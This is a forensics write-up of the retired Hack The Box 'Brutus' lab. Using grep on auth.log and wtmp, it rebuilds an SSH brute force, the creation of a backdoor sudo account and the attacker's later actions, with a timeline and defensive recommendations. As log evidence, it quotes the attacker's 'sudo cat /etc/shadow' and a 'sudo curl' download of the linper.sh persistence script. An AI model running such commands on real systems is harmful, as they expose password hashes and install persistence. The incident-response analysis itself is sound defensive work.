# Hack The Box Sherlock "Brutus": Linux Log Forensics (auth.log and wtmp)

Digital forensics write-up for the retired HTB Sherlock **Brutus**. A Confluence server was brute-forced over SSH. Using only the server's `auth.log` and `wtmp` files, I rebuilt what the attacker did after getting in.

| | |
|---|---|
| Platform | Hack The Box, Sherlock (DFIR), status: Retired |
| Evidence | `auth.log`, `wtmp`, `utmp.py` (parser provided with the case) |
| Workstation | Kali Linux 2026.3 in VMware |
| Tools | `grep`, `sort`, `uniq`, `7z`, `python3` |
| Result | Solved on 10 Dec 2026 |
| Quick read | [SIMPLE-REPORT.md](SIMPLE-REPORT.md) |

> Hack The Box allows write-ups of retired content. This write-up does not include the evidence archive or its password.

## Summary
An attacker at **`65.2.161.68`** guessed the `root` password over SSH, logged in twice, **created a backdoor account `cyberjunkie`**, put it in the `sudo` group, logged back in as that user, **read `/etc/shadow`**, and used `sudo` to **download a Linux persistence script** from GitHub. The whole sequence took about 8 minutes (06:31 to 06:39 log time).

## 1. Setting up the workspace
A Kali Linux VM in VMware, with a working folder `~/htb-brutus`. The standard `unzip` could not open the case archive (it uses AES encryption, "method 99"), so I used `7z` instead.

![Kali workspace](images/01-kali-vm-workspace.png)

## 2. Finding the brute force
`auth.log` has 43 KB of SSH and sudo entries from host `ip-172-31-35-28`. I extracted every IP on a "Failed password" line and counted them.
```
grep "Failed password" auth.log | grep -oE "\b([0-9]{1,3}\.){3}[0-9]{1,3}\b" | sort | uniq -c | sort -nr
```
Result: **48 failed-password lines, all from `65.2.161.68`**.

![Extract and count](images/02-extract-logs-and-bruteforce-count.png)

## 3. Did the guessing succeed?
Searching for accepted passwords from that IP:
```
grep "Accepted password" auth.log | grep "65.2.161.68"
```
- `06:31:40` `root` from port 34782 (`sshd[2411]`)
- `06:32:44` `root` from port 53184 (`sshd[2491]`)
- `06:37:34` `cyberjunkie` from port 43260 (`sshd[2667]`)

![Accepted passwords](images/03-accepted-password-logins.png)

The `wtmp` file is a binary log, so it needs the provided parser (`python3 utmp.py wtmp`). The screenshot shows the parser output (earlier boot and logins from another address, `203.101.190.9`, are visible as a baseline).

![wtmp](images/04-wtmp-parsing-utmp-py.png)

## 4. The two root sessions
Searching for the two root `sshd` processes and the matching "session closed" lines:
```
grep -E "sshd\[(2411|2491)\]|session closed for user root" auth.log
```
- The first root session (`2411`) opened and closed **in the same second** (06:31:40).
- The second (`2491`) ran from **06:32:44 to 06:37:24** and ended with "disconnected by user".

![Sessions](images/05-sshd-sessions-closed-for-root.png)

The `systemd-logind` entries give the session numbers: **session 37** for the second root login, and **session 49** for the later `cyberjunkie` login.

![New sessions](images/06-systemd-new-sessions.png)

## 5. Persistence: a new account
```
grep -E "useradd|new user" auth.log
```
At **06:34:18** a new user `cyberjunkie` (UID/GID 1002, home `/home/cyberjunkie`, shell `/bin/bash`) was created from `/dev/pts/1`.

![New user](images/07-new-user-creation.png)

## 6. Privilege escalation and what the attacker did with it
Widening the search to account changes and `sudo`:
```
grep -E "useradd|groupadd|usermod|sudo:|chpasswd|new user" auth.log
```
- `06:35:15`: `cyberjunkie` added to the `sudo` group.
- `06:37:57`: `sudo /usr/bin/cat /etc/shadow` (reads password hashes).
- `06:39:38`: `sudo /usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`.

![Account changes and sudo](images/08-account-creation-and-sudo-activity.png)

Filtering just that user's sudo activity:
```
grep "sudo:" auth.log | grep "cyberjunkie"
```
![Sudo commands](images/09-sudo-commands-by-cyberjunkie.png)

## Timeline (log time)
| Time | Event |
|---|---|
| 06:31:40 | `root` login from `65.2.161.68` (session opened and closed immediately) |
| 06:32:44 | Second `root` login, session 37 |
| 06:34:18 | Account `cyberjunkie` created |
| 06:35:15 | `cyberjunkie` added to `sudo` |
| 06:37:24 | `root` session 37 ends |
| 06:37:34 | `cyberjunkie` logs in over SSH (session 49) |
| 06:37:57 | `sudo cat /etc/shadow` |
| 06:39:38 | `sudo curl` downloads `linper.sh` from GitHub |

## MITRE ATT&CK mapping
| Technique | Evidence |
|---|---|
| T1110.001 Brute Force: Password Guessing | 48 failed SSH logins from one IP |
| T1078 Valid Accounts / T1021.004 SSH | Successful `root` login from the same IP |
| T1136.001 Create Account: Local Account | `useradd` of `cyberjunkie` |
| T1098 Account Manipulation | `usermod` adding the user to `sudo` |
| T1003.008 OS Credential Dumping: /etc/shadow | `sudo cat /etc/shadow` |
| T1105 Ingress Tool Transfer | `sudo curl` of `linper.sh` |

This mapping is my own analysis from the log lines.

## Indicators
| Type | Value |
|---|---|
| Attacker IP | `65.2.161.68` |
| Backdoor account | `cyberjunkie` (UID 1002) |
| Downloaded script | `https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |
| Targeted host | `ip-172-31-35-28` |

## Recommendations
1. Disable SSH password login for `root` (`PermitRootLogin no`) and use keys only.
2. Add `fail2ban` or similar to block an IP after a handful of failed logins.
3. Alert when a failed-login burst from one IP is followed by a success from the same IP.
4. Alert on `useradd` and on `usermod -aG sudo` outside of change windows.
5. Alert on `sudo` use of `curl`/`wget`, and on reads of `/etc/shadow`.

## Limits of this write-up
- Time stamps are the server's log time, and no time zone is given in the logs.
- `wtmp` was parsed but the screenshot only shows the early part of the output.
- I did not run `linper.sh` or inspect it. What it does is based on its public name and repository.
